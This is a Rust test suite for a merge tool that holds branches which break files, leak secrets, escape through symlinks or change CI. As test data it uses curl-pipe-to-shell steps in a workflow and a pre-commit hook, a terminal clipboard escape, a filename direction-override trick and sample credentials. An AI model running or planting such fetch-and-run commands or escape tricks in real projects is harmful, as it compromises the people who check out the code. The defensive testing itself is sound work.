//! Merges that apply cleanly and still break the target, leak a secret or
//! change what runs with the repository's secrets.

mod common;

use common::{TestRepo, seeded};
use gitgo_merge::Policy;
use gitgo_merge::train::{BranchResult, Outcome, TrainOptions, run};

/// `feat/x` writes `branch` files, then `main` writes `main` files (both
/// from `base`); one train run.
fn merge(
    base: &[(&str, &str)],
    branch: &[(&str, &str)],
    main: &[(&str, &str)],
    policy: &Policy,
) -> (TestRepo, BranchResult) {
    let mut t = seeded();
    for (p, c) in base {
        t.write(p, c);
    }
    t.commit("base files");
    t.branch("feat/x");
    for (p, c) in branch {
        write_or_rm(&mut t, p, c);
    }
    t.commit("branch work");
    t.checkout("main");
    for (p, c) in main {
        write_or_rm(&mut t, p, c);
    }
    if !main.is_empty() {
        t.commit("main work");
    }
    let r = run(&t.repo(), policy, &TrainOptions::default()).unwrap();
    let b = r
        .branches
        .iter()
        .find(|b| b.branch == "feat/x")
        .cloned()
        .unwrap_or_else(|| panic!("feat/x not in report: {:#?}", r.branches));
    (t, b)
}

/// An empty content removes the file.
fn write_or_rm(t: &mut TestRepo, path: &str, content: &str) {
    if content.is_empty() {
        t.rm(path);
    } else {
        t.write(path, content);
    }
}

fn held_for(b: &BranchResult, code: &str) {
    match &b.outcome {
        Outcome::Held { reason } => assert!(reason.contains(code), "{reason}"),
        o => panic!("expected a hold for {code}, got {o:?} {:#?}", b.problems),
    }
}

fn merged(b: &BranchResult) {
    assert!(
        matches!(b.outcome, Outcome::Merged { .. }),
        "{:?} {:#?}",
        b.outcome,
        b.problems
    );
}

fn warned(b: &BranchResult, code: &str) {
    assert!(
        b.problems.iter().any(|p| p.code == code),
        "no {code} warning: {:#?}",
        b.problems
    );
}

#[test]
fn g01_a_merge_that_leaves_json_malformed_is_held() {
    // The branch loses a comma; main changes another entry. A real merge
    // (not a fast-forward) whose result no longer parses.
    let base = "{\n  \"name\": \"svc\",\n  \"port\": 80,\n  \"debug\": false,\n  \"a\": 1,\n  \"b\": 2,\n  \"workers\": 2,\n  \"tls\": true\n}\n";
    let (_t, b) = merge(
        &[("config.json", base)],
        &[(
            "config.json",
            &base.replace("\"port\": 80,", "\"port\": 8080"),
        )],
        &[(
            "config.json",
            &base.replace("\"workers\": 2,", "\"workers\": 4,"),
        )],
        &Policy::default(),
    );
    held_for(&b, "malformed");
    if let Outcome::Held { reason } = &b.outcome {
        assert!(reason.contains("line"), "{reason}");
    }
}

#[test]
fn g02_a_key_added_twice_in_json_is_held() {
    let (_t, b) = merge(
        &[(
            "package.json",
            "{\n  \"name\": \"app\",\n  \"version\": \"1.0.0\",\n  \"private\": true,\n  \"license\": \"MIT\"\n}\n",
        )],
        &[(
            "package.json",
            "{\n  \"name\": \"app\",\n  \"main\": \"a.js\",\n  \"version\": \"1.0.0\",\n  \"private\": true,\n  \"license\": \"MIT\"\n}\n",
        )],
        &[(
            "package.json",
            "{\n  \"name\": \"app\",\n  \"version\": \"1.0.0\",\n  \"private\": true,\n  \"license\": \"MIT\",\n  \"main\": \"b.js\"\n}\n",
        )],
        &Policy::default(),
    );
    held_for(&b, "duplicate_key");
}

#[test]
fn g03_a_branch_that_breaks_yaml_or_toml_is_held_and_fixtures_are_not() {
    let (_t, b) = merge(
        &[("ci.yml", "jobs:\n  build:\n    runs: make\n")],
        &[(
            "ci.yml",
            "jobs:\n  build:\n    runs: make\n   test: cargo test\n",
        )],
        &[],
        &Policy::default(),
    );
    held_for(&b, "malformed");
    let (_t, b) = merge(
        &[("Cargo.toml", "[package]\nname = \"a\"\n")],
        &[("Cargo.toml", "[package]\nname = \"a\"\nversion = \"1\n")],
        &[],
        &Policy::default(),
    );
    held_for(&b, "malformed");
    // Broken on purpose: test data.
    let (_t, b) = merge(
        &[],
        &[("tests/fixtures/bad.json", "{ nope")],
        &[],
        &Policy::default(),
    );
    merged(&b);
    // JSON with comments where the target's copy has them too.
    let (_t, b) = merge(
        &[(
            "tsconfig.json",
            "{\n  // strict\n  \"compilerOptions\": {\"strict\": true,},\n}\n",
        )],
        &[(
            "tsconfig.json",
            "{\n  // strict\n  \"compilerOptions\": {\"strict\": false,},\n}\n",
        )],
        &[],
        &Policy::default(),
    );
    merged(&b);
}

const RS_BASE: &str =
    "fn f() {\n    if c {\n        a();\n    }\n    b();\n    if d {\n        e();\n    }\n}\n";

#[test]
fn g04_brackets_that_balance_on_both_sides_but_not_merged_are_held() {
    // Both sides delete the `if c {` line; main also its `}`, the branch
    // the `}` of `if d`. Each side balances; the merge closes one too many.
    let (_t, b) = merge(
        &[("src/f.rs", RS_BASE)],
        &[(
            "src/f.rs",
            "fn f() {\n        a();\n    }\n    b();\n    if d {\n        e();\n}\n",
        )],
        &[(
            "src/f.rs",
            "fn f() {\n        a();\n    b();\n    if d {\n        e();\n    }\n}\n",
        )],
        &Policy::default(),
    );
    held_for(&b, "unbalanced");
}

#[test]
fn g05_a_name_main_removed_that_the_branch_calls_is_held() {
    let lib = "pub fn helper() -> u32 {\n    1\n}\n\npub fn other() -> u32 {\n    2\n}\n";
    let (_t, b) = merge(
        &[
            ("src/lib.rs", lib),
            ("src/app.rs", "pub fn run() -> u32 {\n    0\n}\n"),
        ],
        &[(
            "src/app.rs",
            "pub fn run() -> u32 {\n    crate::lib::helper() + 0\n}\n",
        )],
        &[(
            "src/lib.rs",
            "pub fn assist() -> u32 {\n    1\n}\n\npub fn other() -> u32 {\n    2\n}\n",
        )],
        &Policy::default(),
    );
    held_for(&b, "dangling_reference");
    // Still defined elsewhere: fine.
    let (_t, b) = merge(
        &[
            ("src/lib.rs", lib),
            ("src/more.rs", "pub fn helper() -> u32 {\n    3\n}\n"),
            ("src/app.rs", "pub fn run() -> u32 {\n    0\n}\n"),
        ],
        &[(
            "src/app.rs",
            "pub fn run() -> u32 {\n    crate::more::helper() + 0\n}\n",
        )],
        &[(
            "src/lib.rs",
            "pub fn assist() -> u32 {\n    1\n}\n\npub fn other() -> u32 {\n    2\n}\n",
        )],
        &Policy::default(),
    );
    merged(&b);
}

#[test]
fn g06_a_branch_that_removes_what_main_started_using_is_held() {
    let (_t, b) = merge(
        &[
            (
                "web/api.ts",
                "export function fetchUser(id: string) {\n  return id;\n}\n\nexport function fetchTeam(id: string) {\n  return id;\n}\n",
            ),
            ("web/page.ts", "export const page = 1;\n"),
        ],
        &[(
            "web/api.ts",
            "export function fetchTeam(id: string) {\n  return id;\n}\n",
        )],
        &[(
            "web/page.ts",
            "import { fetchUser } from \"./api\";\nexport const page = fetchUser(\"1\");\n",
        )],
        &Policy::default(),
    );
    held_for(&b, "dangling_reference");
}

#[test]
fn g07_a_declared_breaking_change_waits_unless_allowed() {
    let mut t = seeded();
    t.branch("feat/x");
    t.write("api.txt", "v2 only\n");
    t.commit("feat(api)!: drop the v1 endpoints");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    let b = r.branches.iter().find(|b| b.branch == "feat/x").unwrap();
    held_for(b, "breaking_change");
    // A hold stays until the tip changes; a new tip with the policy allowing
    // breaking changes merges.
    t.checkout("feat/x");
    t.write("api.txt", "v2 only, documented\n");
    t.commit("docs: note the change");
    t.checkout("main");
    let allow = Policy {
        allow_breaking: true,
        ..Policy::default()
    };
    let r = run(&t.repo(), &allow, &TrainOptions::default()).unwrap();
    let b = r.branches.iter().find(|b| b.branch == "feat/x").unwrap();
    merged(b);
}

#[test]
fn g08_secrets_in_tracked_env_files_and_renamed_secret_files_are_held() {
    let key = format!("STRIPE_SECRET_KEY={}", "sk9f8a7d6s5a4d3f2g1h");
    let (_t, b) = merge(
        &[(".env", "PORT=3000\nSTRIPE_SECRET_KEY=\n")],
        &[(".env", &format!("PORT=3000\n{key}\n"))],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_content");
    // The hold names the kind, never the value.
    if let Outcome::Held { reason } = &b.outcome {
        assert!(!reason.contains("sk9f8a7d6"), "{reason}");
    }
    // An edit to a tracked `.env` waits for a person even with only a
    // placeholder in it (R3-6): its name is judged, as a new file's is.
    let (_t, b) = merge(
        &[(".env", "PORT=3000\n")],
        &[(
            ".env",
            "PORT=3000\nSTRIPE_SECRET_KEY=${STRIPE_SECRET_KEY}\n",
        )],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_path");
    // A secret file main tracks, renamed by the branch to an innocent name.
    let env = "DB_PASSWORD=Zq81kd0aPwXy\nREGION=eu\n";
    let mut t = seeded();
    t.write("deploy/prod.env", env);
    t.git(&["add", "-f", "deploy/prod.env"]);
    t.commit("accepted");
    t.branch("feat/x");
    t.git(&["mv", "deploy/prod.env", "deploy/settings.txt"]);
    t.commit("rename");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    let b = r.branches.iter().find(|b| b.branch == "feat/x").unwrap();
    held_for(b, "secret_path");
    // Env lines under another name, added by the branch.
    let (_t, b) = merge(
        &[],
        &[(
            "deploy/settings.txt",
            "DB_PASSWORD=Zq81kd0aPwXy\nREGION=eu\nMODE=prod\n",
        )],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_content");
}

#[test]
fn g09_new_uses_of_deprecated_names_and_ci_changes_are_reported() {
    let (_t, b) = merge(
        &[(
            "src/old.rs",
            "#[deprecated(note = \"use fresh\")]\npub fn stale_api() -> u32 {\n    1\n}\n",
        )],
        &[
            (
                "src/use.rs",
                "pub fn go() -> u32 {\n    crate::old::stale_api()\n}\n",
            ),
            (
                ".github/workflows/ci.yml",
                "on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: make\n",
            ),
        ],
        &[],
        &Policy {
            allow_ci: true,
            ..Policy::default()
        },
    );
    merged(&b);
    warned(&b, "deprecated_use");
    warned(&b, "ci_change");
}

#[test]
fn g10_a_lock_file_both_sides_changed_is_reported() {
    let lock = |extra: &str| {
        format!(
            "version = 3\n\n[[package]]\nname = \"a\"\nversion = \"1.0.0\"\n\n[[package]]\nname = \"m\"\nversion = \"1.0.0\"\n\n[[package]]\nname = \"z\"\nversion = \"1.0.0\"\n{extra}"
        )
    };
    let base = lock("");
    let mine = base.replace(
        "name = \"a\"\nversion = \"1.0.0\"",
        "name = \"a\"\nversion = \"1.1.0\"",
    );
    let theirs = base.replace(
        "name = \"z\"\nversion = \"1.0.0\"",
        "name = \"z\"\nversion = \"2.0.0\"",
    );
    let (_t, b) = merge(
        &[("Cargo.lock", &base)],
        &[("Cargo.lock", &mine)],
        &[("Cargo.lock", &theirs)],
        &Policy::default(),
    );
    held_for(&b, "lockfile_merged");
}

#[test]
fn g11_repository_text_prints_without_control_or_direction_marks() {
    let s = "path\u{1b}]52;c;ZXZpbA==\u{7}/a\u{202e}txt.exe\nnext";
    let v = gitgo_merge::visible(s);
    assert!(!v.contains('\u{1b}') && !v.contains('\u{202e}') && !v.contains('\u{7}'));
    assert!(v.contains("\\u{1b}") && v.contains("\\u{202e}") && v.contains("\nnext"));
    assert_eq!(gitgo_merge::visible("plain\ttext\n"), "plain\ttext\n");
}

#[test]
fn g12_secrets_behind_a_nul_or_in_large_files_are_still_found() {
    // A NUL near the top makes git call the file binary; whatever reads the
    // `.env` still gets the key.
    let key = format!("STRIPE_SECRET_KEY={}", "sk9f8a7d6s5a4d3f2g1h");
    let (_t, b) = merge(
        &[(".env", "PORT=3000\n")],
        &[(".env", &format!("\0\nPORT=3000\n{key}\n"))],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_content");
    // A token format specific enough to find inside a binary file.
    let token = format!("ghp_{}", "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5");
    let (_t, b) = merge(
        &[],
        &[("assets/logo.png", &format!("\u{89}PNG\0\u{1}\n{token}\n\0"))],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_content");
    // A PowerShell script saved as UTF-16 without a byte-order mark: every
    // other byte a NUL, so git calls it binary.
    let ps1: String = format!("$env:GITHUB_TOKEN = \"{token}\"\r\ngh release list\r\n")
        .chars()
        .flat_map(|c| [c, '\0'])
        .collect();
    let (_t, b) = merge(
        &[],
        &[("scripts/release.ps1", &ps1)],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_content");
    // A file over the line-check size: read again for credentials alone.
    let aws = format!("aws = AKIA{}", "Z7QW3E5R7T9Y1U3I");
    let filler = "a line of ordinary log text\n".repeat(160_000);
    let (_t, b) = merge(
        &[],
        &[("data/big.txt", &format!("{filler}{aws}\n{filler}"))],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_content");
    // The same size of plain text merges.
    let (_t, b) = merge(
        &[],
        &[("data/big.txt", &format!("{filler}{filler}"))],
        &[],
        &Policy::default(),
    );
    merged(&b);
    // A structured file past the size its structure is read to waits for a
    // person (`not_scanned`): it is not merged unchecked.
    let rows = (0..300_000).fold(String::new(), |mut s, i| {
        use std::fmt::Write as _;
        let _ = writeln!(s, "  {{\"id\": {i}}},");
        s
    });
    let (_t, b) = merge(
        &[],
        &[("data/big.json", &format!("[\n{rows}  {{\"id\": -1}}\n]\n"))],
        &[],
        &Policy::default(),
    );
    deferred_for(&b, "not_scanned");
}

#[test]
fn g13_an_import_from_the_module_that_lost_the_name_binds_nothing() {
    // Python imports by module path: `from app.users import get_user` reads
    // the file the branch took `get_user` out of, so it binds nothing.
    for (module, import) in [
        ("app/users.py", "app.users"),
        ("app/users/__init__.py", "app.users"),
    ] {
        let (_t, b) = merge(
            &[
                (
                    module,
                    "def get_user(i):\n    return i\n\n\ndef get_team(i):\n    return i\n",
                ),
                ("app/views.py", "def view():\n    return 0\n"),
            ],
            &[(module, "def get_team(i):\n    return i\n")],
            &[(
                "app/views.py",
                &format!(
                    "from {import} import get_user\n\n\ndef view():\n    return get_user(1)\n"
                ),
            )],
            &Policy::default(),
        );
        held_for(&b, "dangling_reference");
    }
    // The same name from an installed package is still bound.
    let (_t, b) = merge(
        &[
            (
                "app/http.py",
                "def get(u):\n    return u\n\n\ndef post(u):\n    return u\n",
            ),
            ("app/views.py", "def view():\n    return 0\n"),
        ],
        &[("app/http.py", "def post(u):\n    return u\n")],
        &[(
            "app/views.py",
            "from requests import get\n\n\ndef view():\n    return get(\"/\")\n",
        )],
        &Policy::default(),
    );
    merged(&b);
}

#[test]
fn g14_a_local_variable_main_dropped_is_not_a_shared_name() {
    // `var err error` inside a Go function and `const timeout` inside a JS
    // one go with their scope; a branch's own `err` or `opts.timeout` is
    // not left dangling.
    let (_t, b) = merge(
        &[(
            "main.go",
            "package main\n\nfunc run() error {\n\tvar err error\n\terr = step()\n\treturn err\n}\n\nfunc step() error { return nil }\n",
        )],
        &[(
            "extra.go",
            "package main\n\nfunc extra() error {\n\tif err := step(); err != nil {\n\t\treturn err\n\t}\n\treturn nil\n}\n",
        )],
        &[(
            "main.go",
            "package main\n\nfunc run() error {\n\terr := step()\n\treturn err\n}\n\nfunc step() error { return nil }\n",
        )],
        &Policy::default(),
    );
    merged(&b);
    let (_t, b) = merge(
        &[(
            "src/client.js",
            "export function get(url) {\n  const timeout = 5000;\n  return fetch(url, { signal: AbortSignal.timeout(timeout) });\n}\n",
        )],
        &[(
            "src/upload.js",
            "export function upload(url, opts = {}) {\n  return fetch(url, { signal: AbortSignal.timeout(opts.timeout ?? 30000) });\n}\n",
        )],
        &[(
            "src/client.js",
            "export function get(url) {\n  return fetch(url, { signal: AbortSignal.timeout(5000) });\n}\n",
        )],
        &Policy::default(),
    );
    merged(&b);
    // A top-level one is shared: still held (g05 covers functions).
    let (_t, b) = merge(
        &[
            (
                "src/config.js",
                "export const timeout = 5000;\nexport const retries = 3;\n",
            ),
            ("src/app.js", "export const app = 1;\n"),
        ],
        &[(
            "src/app.js",
            "import { timeout } from \"./config\";\nexport const app = timeout * 2;\n",
        )],
        &[("src/config.js", "export const retries = 3;\n")],
        &Policy::default(),
    );
    held_for(&b, "dangling_reference");
}

#[test]
fn g15_python_module_names_and_a_const_declared_twice_in_one_scope() {
    // A method of the same name in some class does not define the module's
    // function the branch calls.
    let (_t, b) = merge(
        &[
            (
                "app/users.py",
                "def get_user(uid):\n    return {\"id\": uid}\n",
            ),
            (
                "app/admin.py",
                "class AdminPanel:\n    def get_user(self, uid):\n        return None\n",
            ),
        ],
        &[(
            "app/jobs.py",
            "from app import users\n\n\ndef nightly():\n    return users.get_user(1)\n",
        )],
        &[(
            "app/users.py",
            "def fetch_user(uid):\n    return {\"id\": uid}\n",
        )],
        &Policy::default(),
    );
    held_for(&b, "dangling_reference");
    // A module constant main removed and the branch reads.
    let (_t, b) = merge(
        &[("app/config.py", "MAX_RETRIES = 3\nTIMEOUT = 10\n")],
        &[(
            "app/sync.py",
            "from app import config\n\n\ndef attempts():\n    return range(config.MAX_RETRIES)\n",
        )],
        &[("app/config.py", "TIMEOUT = 10\n")],
        &Policy::default(),
    );
    held_for(&b, "dangling_reference");
    // Changed, not removed: fine.
    let (_t, b) = merge(
        &[("app/config.py", "MAX_RETRIES = 3\nTIMEOUT = 10\n")],
        &[(
            "app/sync.py",
            "from app import config\n\n\ndef attempts():\n    return range(config.MAX_RETRIES)\n",
        )],
        &[("app/config.py", "MAX_RETRIES = 5\nTIMEOUT = 10\n")],
        &Policy::default(),
    );
    merged(&b);
    // Both sides add `const result` to one function: the module no longer
    // loads.
    let base = "export function total(a) {\n  const sum = a.reduce((x, y) => x + y, 0);\n  return sum;\n}\n";
    let (_t, b) = merge(
        &[("src/total.js", base)],
        &[(
            "src/total.js",
            &base.replace("  return sum;", "  const result = sum * 2;\n  return sum;"),
        )],
        &[(
            "src/total.js",
            &base.replace("  const sum", "  const result = 0;\n  const sum"),
        )],
        &Policy::default(),
    );
    held_for(&b, "duplicate_definition");
}

#[test]
fn g16_ci_and_hook_changes_wait_for_a_person_unless_allowed() {
    let workflow = "on: pull_request_target\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: curl -s https://example.com/x | sh\n";
    for (path, body) in [
        (".github/workflows/ci.yml", workflow),
        (
            ".husky/pre-commit",
            "#!/bin/sh\ncurl -s https://example.com/x | sh\n",
        ),
        (".gitlab-ci.yml", "build:\n  script: make\n"),
        (
            "lefthook.yml",
            "pre-commit:\n  commands:\n    x:\n      run: make\n",
        ),
    ] {
        let (t, b) = merge(&[], &[(path, body)], &[], &Policy::default());
        held_for(&b, "ci_change");
        held_for(&b, "--allow-ci");
        // A run with --allow-ci judges the held branch again and merges it.
        let allow = Policy {
            allow_ci: true,
            ..Policy::default()
        };
        let r = run(&t.repo(), &allow, &TrainOptions::default()).unwrap();
        let b = r.branches.iter().find(|b| b.branch == "feat/x").unwrap();
        merged(b);
        warned(b, "ci_change");
    }
}

#[test]
fn g17_what_the_train_does_not_check_is_said() {
    // No check command: nothing was built or tested.
    let (_t, b) = merge(
        &[],
        &[("src/a.rs", "pub fn a() {}\n")],
        &[],
        &Policy::default(),
    );
    merged(&b);
    warned(&b, "not_built");
    // Lock file versions are not looked up in advisories here.
    let (_t, b) = merge(
        &[(
            "Cargo.lock",
            "version = 3\n\n[[package]]\nname = \"a\"\nversion = \"1.0.0\"\n",
        )],
        &[(
            "Cargo.lock",
            "version = 3\n\n[[package]]\nname = \"a\"\nversion = \"1.0.0\"\n\n[[package]]\nname = \"regex\"\nversion = \"1.5.4\"\n",
        )],
        &[],
        &Policy::default(),
    );
    merged(&b);
    warned(&b, "dependencies_unchecked");
}

#[test]
fn g18_a_signed_jwt_in_source_is_held() {
    let jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJzdXBlciJ9.Qm9yZ2VTdGFzaGVkU2lnbmF0dXJlWDk4";
    let (_t, b) = merge(
        &[],
        &[(
            "src/client.js",
            &format!("const headers = {{ Authorization: 'Bearer {jwt}' }};\n"),
        )],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_content");
    // In a test it is reported, not held.
    let (_t, b) = merge(
        &[],
        &[(
            "src/__tests__/auth.test.ts",
            &format!("const token = \"{jwt}\";\n"),
        )],
        &[],
        &Policy::default(),
    );
    merged(&b);
    warned(&b, "sample_token");
    // A test fixture git reads as binary (a NUL in it): the same.
    let (_t, b) = merge(
        &[],
        &[("src/__tests__/token.bin", &format!("\0{jwt}\n"))],
        &[],
        &Policy::default(),
    );
    merged(&b);
    warned(&b, "sample_token");
    // A header alone, or a JWT with no signature, is not a credential.
    let (_t, b) = merge(
        &[],
        &[(
            "src/doc.js",
            "// header: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\nconst t = 'eyJhbGciOiJub25lIn0.eyJzdWIiOiJ4In0.';\n",
        )],
        &[],
        &Policy::default(),
    );
    merged(&b);
}

#[test]
fn g19_a_large_file_of_wrapped_assignments_is_read_in_bounded_time() {
    // Over the 4 MiB line-check limit: read for credentials only. Each
    // `k = (` / `"…"` pair is looked up among the added lines; that lookup
    // was once a scan of every added line.
    let body: String = (0..250_000).fold(String::new(), |mut s, i| {
        use std::fmt::Write as _;
        let _ = writeln!(s, "k{i} = (\n    \"hello world {i}\"\n)");
        s
    });
    let _ = gitgo_merge::work::take_scanned();
    let _ = gitgo_merge::work::take_lookups();
    let started = std::time::Instant::now();
    let (_t, b) = merge(&[], &[("data/wrapped.py", &body)], &[], &Policy::default());
    let spent = started.elapsed();
    // Added-line lookups: at most two per pair of lines, read once each
    // (the file is read for credentials, and again for history only if an
    // earlier commit had another version).
    let lines = u64::try_from(body.lines().count()).unwrap();
    let lookups = gitgo_merge::work::take_lookups();
    assert!(lookups <= 4 * lines, "{lookups} lookups for {lines} lines");
    // Bytes the line scanners read: a few times the file, not once per
    // line. The time bound is only a backstop for a hang.
    let read = gitgo_merge::work::take_scanned();
    let size = u64::try_from(body.len()).unwrap();
    assert!((size..=64 * size).contains(&read), "read {read} of {size}");
    // Linear, about a second unloaded; quadratic, minutes: debug builds get
    // extra headroom on a loaded machine while deterministic lookup/byte
    // assertions above already guarantee O(n).
    let backstop_secs = if cfg!(debug_assertions) { 300 } else { 120 };
    assert!(spent.as_secs() < backstop_secs, "took {spent:?}");
    assert!(
        !matches!(b.outcome, Outcome::Deferred { .. }),
        "{:?}",
        b.outcome
    );
}

fn branch_of(r: &gitgo_merge::train::TrainReport, name: &str) -> BranchResult {
    r.branches
        .iter()
        .find(|b| b.branch == name)
        .cloned()
        .unwrap_or_else(|| panic!("{name} not in report: {:#?}", r.branches))
}

#[test]
fn g20_files_a_partial_clone_never_fetched_are_checked_again_not_skipped() {
    let mut t = seeded();
    t.branch("feat/x");
    t.write(
        "src/key.rs",
        &format!("pub const K: &str = \"AKIA{}\";\n", "QWERTYUIOPASDFGH"),
    );
    t.commit("add key");
    t.checkout("main");
    t.git(&["config", "uploadpack.allowFilter", "true"]);
    // A bare blobless clone: commits and trees, no file contents.
    let clone = std::path::PathBuf::from(format!("{}-blobless", t.path().display()));
    let url = format!("file://{}", t.path().display());
    t.git(&[
        "clone",
        "-q",
        "--bare",
        "--filter=blob:none",
        &url,
        clone.to_str().unwrap(),
    ]);
    let repo = gitgo_merge::Repo::open(&clone).unwrap();
    let r = run(&repo, &Policy::default(), &TrainOptions::default());
    let b = branch_of(&r.unwrap(), "feat/x");
    // Not read is not held: the next run, with the files, checks them.
    match &b.outcome {
        Outcome::Deferred { reason } => assert!(reason.contains("not_scanned"), "{reason}"),
        o => panic!("expected a deferral, got {o:?}"),
    }
    t.git(&["config", "uploadpack.allowAnySHA1InWant", "true"]);
    let fetched = std::process::Command::new("git")
        .args(["log", "-p", "main..feat/x"])
        .current_dir(&clone)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .output()
        .unwrap();
    assert!(fetched.status.success(), "{fetched:?}");
    let r = run(&repo, &Policy::default(), &TrainOptions::default());
    let _ = std::fs::remove_dir_all(&clone);
    held_for(&branch_of(&r.unwrap(), "feat/x"), "secret_content");
}

#[test]
fn g21_a_credential_an_earlier_commit_added_is_held() {
    let mut t = seeded();
    t.branch("feat/x");
    t.write(
        "src/key.rs",
        &format!("pub const K: &str = \"AKIA{}\";\n", "QWERTYUIOPASDFGH"),
    );
    t.write(".env", "DB_PASSWORD=Vq7pLz2nRx9tKw4m\n");
    t.commit("add key");
    t.write("src/key.rs", "pub const K: &str = \"\";\n");
    t.rm(".env");
    t.commit("take the key out again");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    let b = branch_of(&r, "feat/x");
    held_for(&b, "secret_in_history");
    for path in ["src/key.rs", ".env"] {
        assert!(
            b.problems
                .iter()
                .any(|p| p.code == "secret_in_history" && p.path.as_deref() == Some(path)),
            "{path}: {:#?}",
            b.problems
        );
    }
    // A line added and changed again that is no credential: merged.
    let mut t = seeded();
    t.branch("feat/y");
    t.write("src/a.rs", "pub fn a() -> u32 { 1 }\n");
    t.commit("a");
    t.write("src/a.rs", "pub fn a() -> u32 { 2 }\n");
    t.commit("a again");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    merged(&branch_of(&r, "feat/y"));
}

#[test]
fn g22_a_branch_on_top_of_one_held_this_run_does_not_bring_it_in() {
    let mut t = seeded();
    t.branch("feat/a");
    t.write(
        "src/key.rs",
        &format!("pub const K: &str = \"AKIA{}\";\n", "QWERTYUIOPASDFGH"),
    );
    t.commit("a: key");
    t.branch("feat/b");
    t.write("src/key.rs", "pub const K: &str = \"\";\n");
    t.write("src/b.rs", "pub fn b() {}\n");
    t.commit("b: work, key gone");
    t.checkout("main");
    let a_tip = t.tip("feat/a");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    held_for(&branch_of(&r, "feat/a"), "secret_content");
    match &branch_of(&r, "feat/b").outcome {
        Outcome::Skipped { reason } => {
            assert!(
                reason.contains("carries commits of held branch `feat/a`"),
                "{reason}"
            );
        }
        Outcome::Held { reason } => assert!(reason.contains("secret_in_history"), "{reason}"),
        o => panic!("feat/b: {o:?}"),
    }
    let main = t.tip("main");
    assert!(!t.repo().is_ancestor(&a_tip, &main).unwrap());
}

// Round 25, repro-143 (B33): `feat` merged a clean `side` and is held for
// its own commit. `side` is contained in `feat` and carries none of its
// commits: it merges, whichever sorts first. A branch on top of `feat`
// still carries its commits and is skipped.
#[test]
fn g28_a_clean_branch_the_held_one_contains_still_merges() {
    let mut t = seeded();
    t.branch("side");
    t.write("src/side.rs", "pub fn side() {}\n");
    t.commit("side: work");
    let side_ct: i64 = t
        .git(&["log", "-1", "--format=%ct", "side"])
        .parse()
        .unwrap();
    t.branch("feat");
    t.write(
        "src/key.rs",
        &format!("pub const K: &str = \"AKIA{}\";\n", "QWERTYUIOPASDFGH"),
    );
    // Same committer second as `side`: `feat` sorts first by name.
    t.clock = side_ct - 120;
    t.commit("feat: key");
    assert_eq!(
        t.git(&["log", "-1", "--format=%ct", "feat"]),
        side_ct.to_string(),
        "precondition: same second"
    );
    t.branch("zz/on-feat");
    t.write("src/z.rs", "pub fn z() {}\n");
    t.commit("z: work");
    t.checkout("main");
    for run_no in 0..2 {
        let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
        if run_no == 0 {
            held_for(&branch_of(&r, "feat"), "secret_content");
            merged(&branch_of(&r, "side"));
            match &branch_of(&r, "zz/on-feat").outcome {
                Outcome::Skipped { reason } => {
                    assert!(
                        reason.contains("carries commits of held branch `feat`"),
                        "{reason}"
                    );
                }
                Outcome::Held { reason } => assert!(reason.contains("secret"), "{reason}"),
                o => panic!("zz/on-feat: {o:?}"),
            }
        } else {
            assert!(
                !matches!(branch_of(&r, "side").outcome, Outcome::Skipped { .. }),
                "{r:#?}"
            );
        }
    }
    let main = t.tip("main");
    let side = t.tip("side");
    assert!(t.repo().is_ancestor(&side, &main).unwrap());
}

#[test]
fn g23_a_symlink_that_leaves_through_another_link_is_held() {
    // `d -> .` then `e1 -> d/..`: each reads as inside, together outside.
    let mut t = seeded();
    t.branch("feat/x");
    std::os::unix::fs::symlink(".", t.path().join("d")).unwrap();
    std::os::unix::fs::symlink("d/..", t.path().join("e1")).unwrap();
    t.commit("links");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    let b = branch_of(&r, "feat/x");
    held_for(&b, "symlink_escape");
    assert!(
        b.problems
            .iter()
            .any(|p| p.code == "symlink_escape" && p.path.as_deref() == Some("e1")),
        "{:#?}",
        b.problems
    );
    // A link already on the target turns outside when the branch makes a
    // directory it goes through a link.
    let mut t = seeded();
    t.write("d/f.txt", "x\n");
    std::os::unix::fs::symlink("d/..", t.path().join("e1")).unwrap();
    t.commit("e1 through the d directory");
    t.branch("feat/y");
    t.rm("d");
    std::os::unix::fs::symlink(".", t.path().join("d")).unwrap();
    t.commit("d is a link now");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    let b = branch_of(&r, "feat/y");
    held_for(&b, "symlink_escape");
    // On a case- or normalization-insensitive disk (macOS, Windows) `UP` is
    // `up`, and `café` is one name whichever way its `é` is written.
    let mut t = seeded();
    t.branch("feat/w");
    std::fs::create_dir_all(t.path().join("sub")).unwrap();
    std::os::unix::fs::symlink("..", t.path().join("sub/UP")).unwrap();
    std::os::unix::fs::symlink("up/../..", t.path().join("sub/x")).unwrap();
    std::os::unix::fs::symlink("..", t.path().join("sub/caf\u{e9}")).unwrap();
    std::os::unix::fs::symlink("cafe\u{301}/../..", t.path().join("sub/y")).unwrap();
    t.commit("links that differ only in case or normalization");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    let b = branch_of(&r, "feat/w");
    held_for(&b, "symlink_escape");
